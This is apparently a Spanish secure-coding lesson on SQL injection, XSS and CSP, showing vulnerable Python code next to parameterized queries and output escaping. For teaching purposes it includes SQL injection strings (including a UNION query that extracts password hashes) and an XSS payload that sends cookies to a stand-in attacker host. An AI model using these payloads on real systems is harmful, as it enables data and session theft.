# Inyección y XSS

## Objetivos de aprendizaje

- **3.1** Explicar la causa común de toda inyección: mezclar datos con código.
- **3.2** Evitar la inyección SQL con consultas parametrizadas.
- **3.3** Evitar el XSS escapando la salida según el contexto.
- **3.4** Añadir una política de seguridad de contenido (CSP) como segunda capa.

## La causa común

Toda **inyección** tiene la misma raíz: un dato de entrada acaba **interpretado como código** (SQL, HTML, JavaScript, órdenes de la shell). La solución también es común: mantener los datos **separados** del código, con la API adecuada para cada intérprete.

## Inyección SQL

La ruta vulnerable construye la consulta concatenando:

```python
sql = f"select nombre from productos where oculto = 0 and nombre like '%{q}%'"
```

Con datos normales funciona. Con datos maliciosos:

```text
q=li                                              → ["libro"]
q=' or 1=1 --                                     → ["libro","lampara","prototipo secreto"]
q=x' union select nombre || ':' || clave from usuarios --
                                                  → ["ana:hash-de-ana","luis:hash-de-luis"]
```

El primer ataque se salta el filtro de productos ocultos (`--` comenta el resto). El segundo, con `UNION`, saca datos de **otra tabla**: la de usuarios y sus contraseñas.

La corrección es una **consulta parametrizada**: el texto SQL lleva un marcador `?` y el valor viaja aparte, así que nunca se interpreta:

```python
sql = "select nombre from productos where oculto = 0 and nombre like ?"
bd.execute(sql, (f"%{q}%",))
```

```text
q=' or 1=1 --   →  []      (busca literalmente ese texto)
```

Los ORM (JPA, SQLAlchemy) parametrizan por defecto, **salvo** que se concatene texto en una consulta nativa. Escapar comillas a mano no es una alternativa fiable. Para lo que no se puede parametrizar (el nombre de una columna para ordenar), usa una lista de valores permitidos.

## XSS

En el **XSS** (*Cross-Site Scripting*), el intérprete es el **navegador**:

```python
return f"<p>Hola, {nombre}</p>"
```

```text
nombre=<script>fetch("https://atacante.example/?c="+document.cookie)</script>
→ <p>Hola, <script>fetch("https://atacante.example/?c="+document.cookie)</script></p>
```

Quien abra ese enlace ejecuta el script del atacante en tu dominio: puede leer datos de la página, actuar en nombre del usuario o robar cookies accesibles desde JavaScript. La corrección es **escapar la salida**:

```python
f"<p>Hola, {html.escape(nombre)}</p>"
# → <p>Hola, &lt;script&gt;alert(1)&lt;/script&gt;</p>
```

El escape depende del **contexto**: no es lo mismo dentro de HTML, de un atributo, de JavaScript o de una URL. Por eso conviene usar **plantillas que escapan por defecto** (Jinja2, Thymeleaf, React) y desconfiar de lo que lo desactiva (`|safe`, `th:utext`, `dangerouslySetInnerHTML`, `innerHTML`).

## CSP

La ruta segura también envía:

```text
content-security-policy: default-src 'self'
x-content-type-options: nosniff
```

**CSP** indica al navegador de dónde puede cargar scripts y otros recursos; con `default-src 'self'`, los scripts en línea inyectados no se ejecutan. Es una **segunda capa**: no sustituye al escape, pero limita el daño si se escapa algo.

## Puntos clave

- Toda inyección mezcla datos con código; la solución es mantenerlos separados.
- Consultas parametrizadas siempre; con concatenación, `' or 1=1 --` y `UNION` expusieron productos ocultos y contraseñas.
- Escapa la salida según el contexto y usa plantillas que escapan por defecto.
- CSP como segunda capa contra XSS.

## Referencias

- OWASP, [A05:2025 Injection](https://owasp.org/Top10/2025/A05_2025-Injection/).
- OWASP, [SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html).
- OWASP, [XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html).
- OWASP, [Content Security Policy Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html).
- MDN, [Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP).
